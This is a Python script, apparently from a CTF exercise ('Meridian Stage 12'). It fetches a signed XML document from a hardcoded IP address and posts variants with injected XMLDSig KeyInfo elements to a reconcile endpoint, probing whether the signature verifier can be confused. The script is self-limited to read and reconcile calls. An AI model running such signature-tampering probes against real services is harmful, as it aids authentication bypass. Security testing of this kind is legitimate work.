#!/usr/bin/env python3
"""Meridian CTF Stage 12: bounded XMLDSig KeyInfo differential test.

READ/RECONCILE ONLY. Never calls commit; never replays receipts.
Usage: py meridian_stage12_keyinfo.py 89.108.127.99 8097
"""
import argparse
import datetime as dt
import json
import pathlib
import time
import urllib.error
import urllib.request
import zipfile

DOC = '/api/documents/CLR-2610-071.xml'
RECONCILE = '/api/imports/reconcile'


def fetch(base, name, path, body=None):
    method = 'POST' if body is not None else 'GET'
    headers = {'User-Agent': 'Meridian-CTF-KeyInfo-Differential/1.0', 'Accept': 'application/json, */*'}
    if body is not None:
        headers['Content-Type'] = 'application/xml'
    req = urllib.request.Request(base + path, data=body, headers=headers, method=method)
    started = dt.datetime.now(dt.timezone.utc).isoformat()
    try:
        with urllib.request.urlopen(req, timeout=20) as res:
            status, content, h = res.status, res.read(300000), dict(res.headers)
    except urllib.error.HTTPError as ex:
        status, content, h = ex.code, ex.read(300000), dict(ex.headers)
    except Exception as ex:
        status, content, h = 0, str(ex).encode(), {}
    result = dict(name=name, method=method, path=path, status=status,
                  response=content.decode('utf-8', 'replace'), response_headers=h, at=started)
    return result, content


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument('host', nargs='?', default='89.108.127.99')
    ap.add_argument('port', nargs='?', type=int, default=8097)
    ap.add_argument('--output', default='meridian_stage12_dump.zip')
    args = ap.parse_args()
    base = f'http://{args.host}:{args.port}'
    trace = []
    files = {}
    original_result, src = fetch(base, 'fresh_signed_document', DOC)
    trace.append(original_result)
    if original_result['status'] != 200 or b'</ds:SignatureValue>' not in src:
        print('Unable to fetch signed document; HTTP', original_result['status'])
        print(original_result['response'][:300]); return
    signature_marker = b'</ds:SignatureValue>'
    cases = {
        'original_control': src,
        'keyname_inside_signature': src.replace(signature_marker,
            signature_marker + b'<ds:KeyInfo><ds:KeyName>INST-071-A</ds:KeyName></ds:KeyInfo>', 1),
        'retrievalmethod_inside_signature': src.replace(signature_marker,
            signature_marker + b'<ds:KeyInfo><ds:RetrievalMethod URI="#INST-071-A"/></ds:KeyInfo>', 1),
    }
    for i, (name, body) in enumerate(cases.items()):
        if i: time.sleep(2.5)
        files[f'payloads/{name}.xml'] = body
        result, _ = fetch(base, name, RECONCILE, body)
        trace.append(result)
        try:
            data = json.loads(result['response'])
            detail = data.get('detail') or data.get('error') or str(data)[:150]
        except Exception:
            detail = result['response'].strip()[:150]
        print(f'{name:34} HTTP {result["status"]}  {detail}')
        # Stop on anything different from known control error or rate limiting.
        if result['status'] == 429:
            print('Rate-limited: stop. Retry later, do not immediately rerun.'); break
        if name != 'original_control' and (result['status'] != 422 or detail != 'Historic authorization reference missing'):
            print('Response changed! No commit has been made; inspect the saved response.'); break
    with zipfile.ZipFile(args.output, 'w', compression=zipfile.ZIP_DEFLATED) as z:
        z.writestr('trace.json', json.dumps(trace, ensure_ascii=False, indent=2))
        z.writestr('README.txt', 'Stage12: 1 control + 2 standard XMLDSig KeyInfo layouts. GET and POST reconcile only. NO COMMIT.\n')
        for name, payload in files.items(): z.writestr(name, payload)
    print('Saved:', pathlib.Path(args.output).resolve())

if __name__ == '__main__': main()